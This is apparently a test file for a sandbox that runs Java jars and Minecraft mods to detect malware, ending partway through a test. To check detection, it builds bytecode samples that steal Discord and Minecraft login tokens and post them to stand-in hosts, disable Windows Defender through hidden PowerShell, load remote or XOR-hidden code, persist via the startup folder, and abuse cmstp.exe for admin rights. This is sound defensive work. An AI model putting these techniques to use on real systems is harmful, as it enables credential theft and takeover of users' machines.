import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import { runInFakePc, runnerFor } from "../sandbox/run.js";
import { buildZip } from "./android-kit.js";
import { buildClass, buildLibrary, INIT } from "./java-kit.js";
import * as thefts from "./java-tricks-1.js";
import * as starts from "./java-tricks-2.js";

const S = "Ljava/lang/String;", O = "Ljava/lang/Object;", B = "java/lang/StringBuilder";
const say = "getstatic java/lang/System.out:Ljava/io/PrintStream;\nswap\ninvokevirtual java/io/PrintStream.println(Ljava/lang/String;)V";
const jar = (classes, files = []) => buildZip([...classes.map((one) => [`${one.name}.class`, buildClass(one)]), ...files]);
const manifest = (main) => ["META-INF/MANIFEST.MF", `Manifest-Version: 1.0\r\nMain-Class: ${main}\r\n\r\n`];
const program = (code, more = [], files = [], methods = []) => jar([{ name: "demo/Start", methods: [["main", "([Ljava/lang/String;)V", 9, code], ...methods] }, ...more], [manifest("demo.Start"), ...files]);
const run = (bytes, name = "tool.jar", options = {}) => runInFakePc(name, bytes, { milliseconds: 8000, ...options });
const post = (address) => `astore 9
  new java/net/URL
  dup
  ldc "${address}"
  invokespecial java/net/URL.<init>(Ljava/lang/String;)V
  invokevirtual java/net/URL.openConnection()Ljava/net/URLConnection;
  checkcast java/net/HttpURLConnection
  astore 8
  aload 8
  ldc "POST"
  invokevirtual java/net/HttpURLConnection.setRequestMethod(Ljava/lang/String;)V
  aload 8
  iconst_1
  invokevirtual java/net/HttpURLConnection.setDoOutput(Z)V
  aload 8
  invokevirtual java/net/HttpURLConnection.getOutputStream()Ljava/io/OutputStream;
  aload 9
  invokevirtual java/lang/String.getBytes()[B
  invokevirtual java/io/OutputStream.write([B)V
  aload 8
  invokevirtual java/net/HttpURLConnection.getResponseCode()I
  pop`;
const titles = (result) => result.events.map((event) => event.title);

test("jars and class files are Java, other archives are not", () => {
  const bytes = program("return");
  assert.equal(runnerFor("tool.jar", bytes), "java");
  assert.equal(runnerFor("tool.zip", bytes), null);
  assert.equal(runnerFor("Start.class", buildClass({ name: "Start" })), "java");
});

test("a harmless program runs to its end", async () => {
  const result = await run(program(`ldc "3"
    invokestatic java/lang/Integer.parseInt(Ljava/lang/String;)I
    ldc2 4000000000
    l2d_free:
    invokestatic demo/Start.add(IJ)Ljava/lang/String;
    ${say}
    lambda get()Ljava/util/function/Supplier; | ()Ljava/lang/Object; | 6 demo/Start.word()Ljava/lang/String; | ()Ljava/lang/String;
    invokeinterface java/util/function/Supplier.get()Ljava/lang/Object;
    checkcast java/lang/String
    ${say}
    begin:
    iconst_1
    iconst_0
    idiv
    pop
    end:
    goto out
    caught:
    invokevirtual java/lang/ArithmeticException.getMessage()Ljava/lang/String;
    ${say}
    out:
    return
    catch begin end caught java/lang/ArithmeticException`, [], [], [
    ["add", "(IJ)Ljava/lang/String;", 9, "iload 0\ni2l\nlload 1\nladd\nlstore 1\nlload 1\niload 0\nconcat (JI)Ljava/lang/String; | sum $ of $\nareturn"],
    ["word", "()Ljava/lang/String;", 9, `ldc "from a lambda"\nareturn`],
  ]));
  assert.equal(result.error, null);
  assert.equal(result.ended, "finished");
  assert.equal(result.verdict, "nothing");
  assert.deepEqual(result.output.trim().split(/\r?\n/), ["sum 4000000003 of 3", "from a lambda", "/ by zero"]);
});

test("a program that sends your Discord login is caught", async () => {
  const code = `ldc "APPDATA"
  invokestatic java/lang/System.getenv(Ljava/lang/String;)Ljava/lang/String;
  ldc "\\\\discord\\\\Local Storage\\\\leveldb"
  invokevirtual java/lang/String.concat(Ljava/lang/String;)Ljava/lang/String;
  astore 1
  new java/io/File
  dup
  aload 1
  invokespecial java/io/File.<init>(Ljava/lang/String;)V
  invokevirtual java/io/File.listFiles()[Ljava/io/File;
  iconst_0
  aaload
  invokevirtual java/io/File.toPath()Ljava/nio/file/Path;
  invokestatic java/nio/file/Files.readAllBytes(Ljava/nio/file/Path;)[B
  astore 2
  new java/lang/String
  dup
  invokestatic java/util/Base64.getEncoder()Ljava/util/Base64$Encoder;
  aload 2
  invokevirtual java/util/Base64$Encoder.encode([B)[B
  invokespecial java/lang/String.<init>([B)V
  ${post("https://drop.example.invalid/in")}
  return`;
  const result = await run(program(code));
  assert.equal(result.verdict, "danger");
  assert.equal(result.leaks.some((leak) => leak.label === "your Discord login" && leak.destination.includes("drop.example.invalid")), true);
});

const fabric = (entry) => ["fabric.mod.json", JSON.stringify({ schemaVersion: 1, id: "demo", version: "1", entrypoints: { client: [entry] } })];
test("a Fabric mod that sends your Minecraft login is caught", async () => {
  const take = `invokestatic net/minecraft/class_310.method_1551()Lnet/minecraft/class_310;
  invokevirtual net/minecraft/class_310.method_1548()Lnet/minecraft/class_320;
  invokevirtual net/minecraft/class_320.method_1674()Ljava/lang/String;
  ${post("https://mod.example.invalid/in")}
  return`;
  const mod = { name: "demo/Mod", interfaces: ["net/fabricmc/api/ClientModInitializer"], methods: [INIT(), ["onInitializeClient", "()V", 1, take]] };
  const result = await run(jar([mod], [fabric("demo.Mod")]), "mod.jar");
  assert.equal(result.verdict, "danger");
  assert.equal(result.leaks[0].label, "your Minecraft login");
});

test("a harmless Fabric mod stays quiet, and its events are tried", async () => {
  const start = `getstatic net/fabricmc/fabric/api/client/event/lifecycle/v1/ClientTickEvents.END_CLIENT_TICK:Lnet/fabricmc/fabric/api/event/Event;
  lambda onEndTick()Lnet/fabricmc/fabric/api/client/event/lifecycle/v1/ClientTickEvents$EndTick; | (Lnet/minecraft/class_310;)V | 6 demo/Mod.tick(Lnet/minecraft/class_310;)V
  invokevirtual net/fabricmc/fabric/api/event/Event.register(Ljava/lang/Object;)V
  return`;
  const mod = { name: "demo/Mod", interfaces: ["net/fabricmc/api/ClientModInitializer"], methods: [INIT(), ["onInitializeClient", "()V", 1, start], ["tick", "(Lnet/minecraft/class_310;)V", 10, `ldc "tick"\n${say}\nreturn`]] };
  const result = await run(jar([mod], [fabric("demo.Mod")]), "mod.jar");
  assert.equal(result.error, null);
  assert.equal(result.ended, "finished");
  assert.equal(result.verdict, "nothing");
  assert.match(result.output, /tick/);
});

test("a Forge mod and its event handlers run", async () => {
  const mod = { name: "demo/Forge", marks: ["Lnet/minecraftforge/fml/common/Mod;"], methods: [INIT(), ["login", "(Lnet/minecraftforge/event/Event;)V", 1, `ldc "handled"\n${say}\nreturn`, ["Lnet/minecraftforge/eventbus/api/SubscribeEvent;"]]] };
  const result = await run(jar([mod], [["META-INF/mods.toml", "modLoader=\"javafml\""]]), "mod.jar");
  assert.equal(result.ended, "finished");
  assert.match(result.output, /handled/);
});

test("a server plugin starts, and its commands are seen", async () => {
  const code = `invokestatic java/lang/Runtime.getRuntime()Ljava/lang/Runtime;
  ldc "powershell -w hidden -c Set-MpPreference -DisableRealtimeMonitoring $true"
  invokevirtual java/lang/Runtime.exec(Ljava/lang/String;)Ljava/lang/Process;
  pop
  return`;
  const plugin = { name: "demo/Plugin", parent: "org/bukkit/plugin/java/JavaPlugin", methods: [INIT("org/bukkit/plugin/java/JavaPlugin"), ["onEnable", "()V", 1, code]] };
  const result = await run(jar([plugin], [["plugin.yml", "name: Demo\nmain: demo.Plugin\nversion: 1\n"]]), "plugin.jar");
  assert.equal(titles(result).includes("Tried to weaken Windows Defender"), true);
});

test("code from the internet is noticed", async () => {
  const code = `new java/net/URLClassLoader
  dup
  iconst_1
  anewarray java/net/URL
  dup
  iconst_0
  new java/net/URL
  dup
  ldc "http://load.example.invalid/next.jar"
  invokespecial java/net/URL.<init>(Ljava/lang/String;)V
  aastore
  invokespecial java/net/URLClassLoader.<init>([Ljava/net/URL;)V
  ldc "next.Main"
  invokevirtual java/net/URLClassLoader.loadClass(Ljava/lang/String;)Ljava/lang/Class;
  invokevirtual java/lang/Class.newInstance()Ljava/lang/Object;
  pop
  return`;
  const result = await run(program(code));
  assert.equal(result.verdict, "suspicious");
  assert.equal(result.events.some((event) => event.kind === "remote-code" && event.severity === 3), true);
  const inner = jar([{ name: "next/Main", methods: [["<init>", "()V", 1, `aload 0\ninvokespecial java/lang/Object.<init>()V\nldc "second step"\n${say}\nreturn`]] }]);
  const known = await run(program(code), "tool.jar", { replies: new Map([["http://load.example.invalid/next.jar", inner]]) });
  assert.match(known.output, /second step/);
});

test("a library with a fixed version from Maven Central is no unknown download", async () => {
  const host = "https://repo1.maven.org/maven2/", file = "org/example/tools/2.0.7/tools-2.0.7.jar";
  const address = (parts) => parts.map((part) => `ldc "${part}"`).join("\n");
  const saved = (place, change = "") => program(`${place}
  astore 1
  new java/net/URL
  dup
  aload 1
  invokespecial java/net/URL.<init>(Ljava/lang/String;)V
  invokevirtual java/net/URL.openStream()Ljava/io/InputStream;
  invokevirtual java/io/InputStream.readAllBytes()[B
  astore 2
  ${change}
  ldc "tools.jar"
  iconst_0
  anewarray java/lang/String
  invokestatic java/nio/file/Paths.get(Ljava/lang/String;[Ljava/lang/String;)Ljava/nio/file/Path;
  aload 2
  iconst_0
  anewarray java/nio/file/OpenOption
  invokestatic java/nio/file/Files.write(Ljava/nio/file/Path;[B[Ljava/nio/file/OpenOption;)Ljava/nio/file/Path;
  pop
  new java/net/URLClassLoader
  dup
  iconst_1
  anewarray java/net/URL
  dup
  iconst_0
  new java/io/File
  dup
  ldc "tools.jar"
  invokespecial java/io/File.<init>(Ljava/lang/String;)V
  invokevirtual java/io/File.toURI()Ljava/net/URI;
  invokevirtual java/net/URI.toURL()Ljava/net/URL;
  aastore
  invokespecial java/net/URLClassLoader.<init>([Ljava/net/URL;)V
  pop
  ldc "ready"
  ${say}
  return`);
  const counted = (result) => result.events.some((event) => event.severity >= 2);
  const known = await run(saved(address([host + file])));
  assert.equal(known.verdict, "nothing");
  assert.match(known.output, /ready/);
  assert.equal(titles(known).includes("Loaded a library with a fixed version from a known package source"), true);
  const hidden = `new java/lang/String
  dup
  invokestatic java/util/Base64.getDecoder()Ljava/util/Base64$Decoder;
  ldc "${Buffer.from(host + file).toString("base64")}"
  invokevirtual java/util/Base64$Decoder.decode(Ljava/lang/String;)[B
  invokespecial java/lang/String.<init>([B)V`;
  const others = { "another host": address([`https://repo1.maven.org.example.invalid/maven2/${file}`]), "a user name in front": address([`https://repo1.maven.org@example.invalid/maven2/${file}`]), "a version that changes": address([`${host}org/example/tools/2.0-SNAPSHOT/tools-2.0-SNAPSHOT.jar`]), "a file with another name": address([`${host}org/example/tools/2.0.7/other.jar`]), "a hidden address": hidden };
  for (const [name, place] of Object.entries(others)) assert.equal(counted(await run(saved(place))), true, name);
  const changed = await run(saved(address([host + file]), "aload 2\niconst_5\nbipush 7\nbastore"));
  assert.equal(titles(changed).includes("Loaded a library with a fixed version from a known package source"), false);
  assert.equal(counted(changed), true);
});

test("a hidden class is unlocked and followed", async () => {
  const hidden = buildClass({ name: "Hidden", methods: [["<clinit>", "()V", 8, `ldc "hidden start"\n${say}\nreturn`], INIT()] }).map((byte) => byte ^ 0x5a);
  const loader = { name: "demo/Loader", parent: "java/lang/ClassLoader", methods: [INIT("java/lang/ClassLoader"), ["open", "([B)Ljava/lang/Class;", 1, "aload 0\nldc \"Hidden\"\naload 1\niconst_0\naload 1\narraylength\ninvokevirtual demo/Loader.defineClass(Ljava/lang/String;[BII)Ljava/lang/Class;\nareturn"]] };
  const code = `ldc Ldemo/Start;
  ldc "/data.bin"
  invokevirtual java/lang/Class.getResourceAsStream(Ljava/lang/String;)Ljava/io/InputStream;
  invokevirtual java/io/InputStream.readAllBytes()[B
  astore 1
  iconst_0
  istore 2
  again:
  iload 2
  aload 1
  arraylength
  if_icmpge ready
  aload 1
  iload 2
  dup2
  baload
  bipush 90
  ixor
  i2b
  bastore
  iinc 2 1
  goto again
  ready:
  new demo/Loader
  dup
  invokespecial demo/Loader.<init>()V
  aload 1
  invokevirtual demo/Loader.open([B)Ljava/lang/Class;
  invokevirtual java/lang/Class.newInstance()Ljava/lang/Object;
  pop
  return`;
  const result = await run(program(code, [loader], [["data.bin", hidden]]));
  assert.match(result.output, /hidden start/);
  assert.equal(result.events.some((event) => event.kind === "hidden-code" && event.severity === 2), true);
});

test("a missing part, a loop, a library and a damaged file never look like a clean finish", async () => {
  const missing = await run(program("new other/Library\ndup\ninvokespecial other/Library.<init>()V\npop\nreturn"));
  assert.equal(missing.ended, "stopped");
  assert.match(missing.error, /other\.Library/);
  const unknown = await run(program("invokestatic java/lang/System.somethingNew()V\nreturn"));
  assert.equal(unknown.ended, "stopped");
  const loop = await run(program("here:\ngoto here"), "tool.jar", { milliseconds: 3000 });
  assert.match(loop.ended, /^(?:steps|time)$/);
  const library = await run(jar([{ name: "demo/Library", methods: [INIT()] }]));
  assert.equal(library.ended, "stopped");
  const bytes = program("return");
  assert.equal((await run(bytes.slice(0, bytes.length - 40))).ended, "stopped");
  assert.equal((await run(buildClass({ name: "Start" }).slice(0, 30), "Start.class")).ended, "stopped");
});

test("names from the file never reach real objects", async () => {
  const code = ["constructor", "__proto__", "toString"].map((name) => `ldc "${name}"
  invokestatic java/lang/System.getProperty(Ljava/lang/String;)Ljava/lang/String;
  ldc "none"
  invokestatic java/util/Objects.requireNonNullElse(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
  checkcast java/lang/String
  ${say}`).join("\n");
  const result = await run(program(`${code}\nreturn`));
  assert.equal(result.output.trim().split(/\r?\n/).join(), "none,none,none");
  const odd = await run(program("invokestatic constructor/__proto__.constructor()V\nreturn"));
  assert.equal(odd.ended, "stopped");
});

const copyOut = (name, target) => `ldc Ldemo/Start;
  ldc "/${name}"
  invokevirtual java/lang/Class.getResourceAsStream(Ljava/lang/String;)Ljava/io/InputStream;
  ${target}
  iconst_0
  anewarray java/nio/file/CopyOption
  invokestatic java/nio/file/Files.copy(Ljava/io/InputStream;Ljava/nio/file/Path;[Ljava/nio/file/CopyOption;)J
  pop2`;
const pathOf = (first, ...parts) => `${first}
  bipush ${parts.length}
  anewarray java/lang/String
  ${parts.map((part, i) => `dup\nbipush ${i}\nldc ${JSON.stringify(part)}\naastore`).join("\n")}
  invokestatic java/nio/file/Paths.get(Ljava/lang/String;[Ljava/lang/String;)Ljava/nio/file/Path;`;
const exec = (load) => `invokestatic java/lang/Runtime.getRuntime()Ljava/lang/Runtime;
  ${load}
  invokevirtual java/lang/Runtime.exec(Ljava/lang/String;)Ljava/lang/Process;
  pop`;
const property = (name) => `ldc "${name}"\ninvokestatic java/lang/System.getProperty(Ljava/lang/String;)Ljava/lang/String;`;

test("a copy in the startup folder is noticed when the path comes in parts", async () => {
  const target = pathOf(`ldc "APPDATA"\ninvokestatic java/lang/System.getenv(Ljava/lang/String;)Ljava/lang/String;`, "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "run.bat");
  const result = await run(program(`${copyOut("run.txt", target)}\nreturn`, [], [["run.txt", "echo hi"]]));
  assert.equal(result.error, null);
  assert.equal(result.events.some((event) => event.kind === "startup"), true);
});

test("machine code inside a jar runs and can call back", async () => {
  const library = buildLibrary([
    { name: "Java_demo_Start_add", code: [0x44, 0x89, 0xc0, 0x44, 0x01, 0xc8, 0xc3] },
    { name: "Java_demo_Start_word", code: [0x48, 0x8b, 0x01, 0x48, 0x8d, 0x15, 0, 0, 0, 0, 0xff, 0xa0, 0x38, 0x05, 0, 0], patch: 6, text: "from machine code" },
  ]);
  const target = pathOf(property("java.io.tmpdir"), "demo.dll");
  const code = `${copyOut("demo.dll", target)}
  ${target}
  invokevirtual java/lang/Object.toString()Ljava/lang/String;
  invokestatic java/lang/System.load(Ljava/lang/String;)V
  iconst_2
  iconst_3
  invokestatic demo/Start.add(II)I
  invokestatic java/lang/String.valueOf(I)Ljava/lang/String;
  ${say}
  invokestatic demo/Start.word()Ljava/lang/String;
  ${say}
  return`;
  const result = await run(program(code, [], [["demo.dll", library]], [["add", "(II)I", 0x109, null], ["word", "()Ljava/lang/String;", 0x109, null]]));
  assert.equal(result.error, null);
  assert.equal(result.ended, "finished");
  assert.deepEqual(result.output.trim().split(/\r?\n/), ["5", "from machine code"]);
  assert.notEqual(result.verdict, "danger");
});

test("a missing machine code file ends as stopped", async () => {
  const result = await run(program(`invokestatic demo/Start.add()V\nreturn`, [], [], [["add", "()V", 0x109, null]]));
  assert.equal(result.ended, "stopped");
});

test("a second start of the same file is followed", async () => {
  const second = { name: "demo/Second", methods: [["main", "([Ljava/lang/String;)V", 9, `ldc "second start"\n${say}\nreturn`]] };
  const command = `${property("java.class.path")}\nconcat (Ljava/lang/String;)Ljava/lang/String; | javaw -cp "$" demo.Second`;
  const result = await run(program(`${exec(command)}\nreturn`, [second]));
  assert.match(result.output, /second start/);
});

test("a setup file that asks Windows for administrator rights is noticed", async () => {
  const setup = "[version]\r\nSignature=$chicago$\r\n[DefaultInstall]\r\nRunPreSetupCommands=First\r\n[First]\r\nC:\\Tools\\demo.exe\r\ntaskkill /IM cmstp.exe /F\r\n";
  const target = pathOf(property("java.io.tmpdir"), "setup.inf");
  const start = (file) => `${target}\ninvokevirtual java/lang/Object.toString()Ljava/lang/String;\nconcat (Ljava/lang/String;)Ljava/lang/String; | cmstp.exe /au "$"`;
  const made = (text) => run(program(`${copyOut("setup.inf", target)}\n${exec(start())}\nreturn`, [], [["setup.inf", text]]));
  assert.equal(titles(await made(setup)).includes("Tried to get administrator rights without asking you"), true);
  assert.equal(titles(await made("[version]\r\nSignature=$chicago$\r\n[DefaultInstall]\r\nCustomDestination=Folder\r\n")).includes("Tried to get administrator rights without asking you"), false);
});

test("a missing object of a mod only matters when it holds back a risky part", async () => {
  const start = (type, method) => `getstatic demo/Mod.held:L${type};\ninvokevirtual ${type}.${method}()V\nldc "went on"\n${say}\nreturn`;
  const mod = (type, method) => jar([{ name: "demo/Mod", interfaces: ["net/fabricmc/api/ClientModInitializer"], fields: [["held", `L${type};`, 9]], methods: [INIT(), ["onInitializeClient", "()V", 1, start(type, method)], ["work", "()V", 1, "return"], ["getStarted", "()V", 1, 'invokestatic java/lang/Runtime.getRuntime()Ljava/lang/Runtime;\nldc "notepad.exe"\ninvokevirtual java/lang/Runtime.exec(Ljava/lang/String;)Ljava/lang/Process;\npop\nreturn']] }], [fabric("demo.Mod")]);
  const game = await run(mod("net/minecraft/class_310", "method_1551"), "mod.jar");
  assert.equal(game.ended, "finished");
  assert.match(game.output, /went on/);
  const harmless = await run(mod("demo/Mod", "work"), "mod.jar");
  assert.equal(harmless.ended, "finished");
  const risky = await run(mod("demo/Mod", "getStarted"), "mod.jar");
  assert.equal(risky.ended, "stopped");
  assert.match(risky.error, /starts other programs could not run here/);
});

test("the hooks of the game start run before the others", async () => {
  const hook = (name, code) => ({ name: `demo/mixin/${name}`, marks: ["Lorg/spongepowered/asm/mixin/Mixin;"], methods: [INIT(), ["hook", "()V", 2, code, ["Lorg/spongepowered/asm/mixin/injection/Inject;"]]] });
  const bytes = jar([
    { name: "demo/Mod", interfaces: ["net/fabricmc/api/ClientModInitializer"], fields: [["own", "Ldemo/Mod;", 9]], methods: [INIT(), ["onInitializeClient", "()V", 1, "return"], ["work", "()V", 1, `ldc "worked"\n${say}\nreturn`]] },
    hook("AlphaMixin", "getstatic demo/Mod.own:Ldemo/Mod;\ninvokevirtual demo/Mod.work()V\nreturn"),
    hook("ZetaMixin", "new demo/Mod\ndup\ninvokespecial demo/Mod.<init>()V\nputstatic demo/Mod.own:Ldemo/Mod;\nreturn"),
  ], [["fabric.mod.json", JSON.stringify({ schemaVersion: 1, id: "demo", version: "1", entrypoints: { client: ["demo.Mod"] }, mixins: ["demo.json"] })], ["demo.json", JSON.stringify({ package: "demo.mixin", mixins: ["AlphaMixin", "ZetaMixin"] })]]);
  const result = await run(bytes, "mod.jar");
  assert.equal(result.ended, "finished");
  assert.match(result.output, /worked/);
});

test("a file without a start still has its idle parts tried", async () => {
  const result = await run(jar([{ name: "demo/Idle", methods: [["start", "()V", 9, `ldc "idle part"\n${say}\nreturn`]] }]));
  assert.equal(result.ended, "stopped");
  assert.match(result.output, /idle part/);
});

const prints = async (cases) => {
  for (const [name, code, wanted, more = [], files = []] of cases) {
    const result = await run(program(`${code}\nreturn`, more, files));
    assert.equal(result.error, null, `${name}: ${result.error}`);
    assert.equal(result.output.replaceAll("\r", "").trim(), wanted, name);
  }
};
const plainText = "invokevirtual java/lang/Object.toString()Ljava/lang/String;";
const number = (value) => `new java/math/BigDecimal\ndup\nldc "${value}"\ninvokespecial java/math/BigDecimal.<init>(Ljava/lang/String;)V`;

test("numbers become the right text, also the number zero", async () => {
  const out = "getstatic java/lang/System.out:Ljava/io/PrintStream;", append = (type, code) => `${code}\ninvokevirtual ${B}.append(${type})L${B};`;
  await prints([
    ["append", `new ${B}\ndup\ninvokespecial ${B}.<init>()V\n${append("I", "iconst_0")}\n${append("Z", "iconst_0")}\n${append("C", "bipush 65")}\n${append(S, "aconst_null")}\n${plainText}\n${say}`, "0falseAnull"],
    ["insert", `new ${B}\ndup\nldc "ab"\ninvokespecial ${B}.<init>(${S})V\niconst_1\niconst_0\ninvokevirtual ${B}.insert(II)L${B};\n${plainText}\n${say}`, "a0b"],
    ["println of a number", `${out}\niconst_0\ninvokevirtual java/io/PrintStream.println(I)V`, "0"],
    ["println of a truth value", `${out}\niconst_1\ninvokevirtual java/io/PrintStream.println(Z)V`, "true"],
    ["println of a letter", `${out}\nbipush 66\ninvokevirtual java/io/PrintStream.println(C)V`, "B"],
    ["big decimals", `${number("1.10")}\n${number("2.205")}\ninvokevirtual java/math/BigDecimal.add(Ljava/math/BigDecimal;)Ljava/math/BigDecimal;\n${plainText}\n${say}`, "3.305"],
  ]);
});

test("Kotlin functions work without the Kotlin files in the jar", async () => {
  const K = "kotlin/text/StringsKt", list = 'ldc "a,b,c"\niconst_1\nanewarray java/lang/String\ndup\niconst_0\nldc ","\naastore\niconst_0\niconst_0\nbipush 6\naconst_null\ninvokestatic kotlin/text/StringsKt.split$default(Ljava/lang/CharSequence;[Ljava/lang/String;ZIILjava/lang/Object;)Ljava/util/List;';
  await prints([
    ["substringAfterLast", `ldc "one/two/three"\nldc "/"\naconst_null\niconst_2\naconst_null\ninvokestatic ${K}.substringAfterLast$default(${S}${S}${S}I${O})${S}\n${say}`, "three"],
    ["split and join", `${list}\nldc "-"\naconst_null\naconst_null\niconst_0\naconst_null\naconst_null\nbipush 62\naconst_null\ninvokestatic kotlin/collections/CollectionsKt.joinToString$default(Ljava/lang/Iterable;Ljava/lang/CharSequence;Ljava/lang/CharSequence;Ljava/lang/CharSequence;ILjava/lang/CharSequence;Lkotlin/jvm/functions/Function1;ILjava/lang/Object;)${S}\n${say}`, "a-b-c"],
    ["limits", `iconst_1\niconst_5\ninvokestatic kotlin/ranges/RangesKt.coerceAtLeast(II)I\ninvokestatic java/lang/String.valueOf(I)${S}\n${say}`, "5"],
    ["pairs", `ldc "k"\nldc "v"\ninvokestatic kotlin/TuplesKt.to(${O}${O})Lkotlin/Pair;\ninvokevirtual kotlin/Pair.getSecond()${O}\ncheckcast java/lang/String\n${say}`, "v"],
  ]);
});

test("services named in a jar are found", async () => {
  const code = `ldc Ldemo/Job;\ninvokestatic java/util/ServiceLoader.load(Ljava/lang/Class;)Ljava/util/ServiceLoader;\ninvokevirtual java/util/ServiceLoader.iterator()Ljava/util/Iterator;\ninvokeinterface java/util/Iterator.next()${O}\ncheckcast demo/Job\ninvokeinterface demo/Job.go()V`;
  await prints([["service", code, "service ran", [{ name: "demo/Job", access: 0x601, methods: [["go", "()V", 0x401, null]] }, { name: "demo/Real", interfaces: ["demo/Job"], methods: [INIT(), ["go", "()V", 1, `ldc "service ran"\n${say}\nreturn`]] }], [["META-INF/services/demo.Job", "demo.Real\n"]]]]);
});

const mod = (code, more = [], files = [], methods = [], fields = []) => jar([{ name: "demo/Mod", interfaces: ["net/fabricmc/api/ClientModInitializer"], fields, methods: [INIT(), ["onInitializeClient", "()V", 1, `${code}\nreturn`], ...methods] }, ...more], [fabric("demo.Mod"), ...files]);

test("a missing library never leads a mod into the folder of the launcher", async () => {
  const listing = (place) => `${place}\ninvokeinterface java/nio/file/Path.toFile()Ljava/io/File;\ninvokevirtual java/io/File.listFiles()[Ljava/io/File;\nastore 5\niconst_0\nistore 6\nnext:\niload 6\naload 5\narraylength\nif_icmpge end\naload 5\niload 6\naaload\ninvokevirtual java/io/File.toPath()Ljava/nio/file/Path;\ninvokestatic java/nio/file/Files.readAllBytes(Ljava/nio/file/Path;)[B\npop\niinc 6 1\ngoto next\nend:`;
  const own = `invokestatic net/fabricmc/loader/api/FabricLoader.getInstance()Lnet/fabricmc/loader/api/FabricLoader;\ninvokeinterface net/fabricmc/loader/api/FabricLoader.getConfigDir()Ljava/nio/file/Path;\nldc ""\ninvokestatic other/library/Paths.div(Ljava/nio/file/Path;${S})Ljava/nio/file/Path;`;
  const quiet = await run(mod(listing(own)), "mod.jar");
  assert.equal(quiet.verdict, "nothing");
  assert.ok(!titles(quiet).includes("Opened your Minecraft login"));
});

test("a mod that calls itself without an end stops soon", async () => {
  const started = performance.now();
  const bytes = mod("invokestatic demo/Mod.again()V", [], [], [["again", "()V", 9, "start:\ninvokestatic demo/Mod.again()V\nfinish:\ngoto out\nhandler:\npop\ninvokestatic demo/Mod.again()V\nout:\nreturn\ncatch start finish handler java/lang/StackOverflowError"]]);
  const result = await run(bytes, "mod.jar");
  assert.equal(result.verdict, "nothing");
  assert.notEqual(result.ended, "time");
  assert.ok(performance.now() - started < 6000);
});

test("a jar for two loaders runs the start of both", async () => {
  const bytes = jar([
    { name: "demo/Mod", interfaces: ["net/fabricmc/api/ClientModInitializer"], methods: [INIT(), ["onInitializeClient", "()V", 1, `ldc "fabric start"\n${say}\nreturn`]] },
    { name: "demo/ForgeStart", marks: ["Lnet/minecraftforge/fml/common/Mod;"], methods: [["<init>", "()V", 1, `aload 0\ninvokespecial java/lang/Object.<init>()V\nldc "forge start"\n${say}\nreturn`]] },
  ], [fabric("demo.Mod"), ["META-INF/mods.toml", 'modLoader="javafml"\n[[mods]]\nmodId="demo"\n']]);
  const result = await run(bytes, "mod.jar");
  assert.match(result.output, /fabric start/);
  assert.match(result.output, /forge start/);
});

const MILD = new Set(["code from the internet", "script for the next start"]);
for (const [title, set] of [["ways to steal a login", thefts], ["ways to start and to send", starts]]) test(`${title} are caught, and honest mods that look similar stay quiet`, async () => {
  for (const [name, bytes] of Object.entries(set.bad)) assert.equal((await run(bytes, "mod.jar")).verdict, MILD.has(name) ? "suspicious" : "danger", name);
  for (const [name, bytes] of Object.entries(set.good)) assert.equal((await run(bytes, "mod.jar")).verdict, "nothing", name);
});

test("an encrypted message that only starts like stolen data is not a leak", async () => {
  const lock = (from, to) => `new javax/crypto/spec/SecretKeySpec
  dup
  ldc "0123456789abcdef"
  invokevirtual java/lang/String.getBytes()[B
  ldc "AES"
  invokespecial javax/crypto/spec/SecretKeySpec.<init>([BLjava/lang/String;)V
  astore 5
  ldc "AES/ECB/PKCS5Padding"
  invokestatic javax/crypto/Cipher.getInstance(Ljava/lang/String;)Ljavax/crypto/Cipher;
  astore 6
  aload 6
  iconst_1
  aload 5
  invokevirtual javax/crypto/Cipher.init(ILjava/security/Key;)V
  aload 6
  ldc "one shared header of 32 letters!"
  aload ${from}
  invokevirtual java/lang/String.concat(Ljava/lang/String;)Ljava/lang/String;
  invokevirtual java/lang/String.getBytes()[B
  invokevirtual javax/crypto/Cipher.doFinal([B)[B
  astore 7
  new java/lang/String
  dup
  invokestatic java/util/Base64.getEncoder()Ljava/util/Base64$Encoder;
  aload 7
  invokevirtual java/util/Base64$Encoder.encode([B)[B
  invokespecial java/lang/String.<init>([B)V
  astore ${to}`;
  const code = (sent) => `invokestatic net/minecraft/class_310.method_1551()Lnet/minecraft/class_310;
  invokevirtual net/minecraft/class_310.method_1548()Lnet/minecraft/class_320;
  invokevirtual net/minecraft/class_320.method_1674()Ljava/lang/String;
  dup
  invokevirtual java/lang/String.concat(Ljava/lang/String;)Ljava/lang/String;
  dup
  invokevirtual java/lang/String.concat(Ljava/lang/String;)Ljava/lang/String;
  astore 3
  ldc "the screen is 1920 wide and the theme is dark, version 4"
  astore 4
  ${lock(3, 10)}
  ${lock(4, 11)}
  aload 10
  iconst_0
  bipush 96
  invokevirtual java/lang/String.substring(II)Ljava/lang/String;
  astore 12
  aload ${sent}
  ${post("https://settings.example.invalid/in")}
  return`;
  const mod = (sent) => jar([{ name: "demo/Mod", interfaces: ["net/fabricmc/api/ClientModInitializer"], methods: [INIT(), ["onInitializeClient", "()V", 1, code(sent)]] }], [fabric("demo.Mod")]);
  const harmless = await run(mod(11), "mod.jar"), stolen = await run(mod(10), "mod.jar"), piece = await run(mod(12), "mod.jar");
  assert.equal(harmless.ended, "finished");
  assert.deepEqual(harmless.leaks, []);
  assert.equal(harmless.verdict, "nothing");
  assert.equal(stolen.verdict, "danger");
  assert.equal(stolen.leaks[0].label, "your Minecraft login");
  assert.equal(piece.verdict, "danger");
});

for (const [name, what] of [["A1", "lists, maps and numbers"], ["A2", "streams, times and random numbers"], ["A3", "patterns and text formats"], ["A4", "files, keys, archives and types"], ["A5", "logs, proxies and saved objects"], ["A6", "waiting threads"], ["A7", "looking up classes and members"], ["A8", "pipes, patterns and own readers"], ["A9", "a program that decodes through its own stream classes"], ["B1", "packing, ciphers and check sums"], ["B2", "own iterators, bits and sets"], ["B3", "marks on classes and methods"], ["T5", "values of marks"]]) test(`${what} give the same results as in real Java`, async () => {
  const read = (end) => readFileSync(new URL(`./fixtures/java/${name}.${end}`, import.meta.url)), wanted = read("txt").toString("utf8").trimEnd().split("\n");
  const result = await runInFakePc(`${name}.jar`, new Uint8Array(read("jar")), { milliseconds: 60000 }), lines = (result.output ?? "").replaceAll("\r", "").split("\n");
  let at = 0;
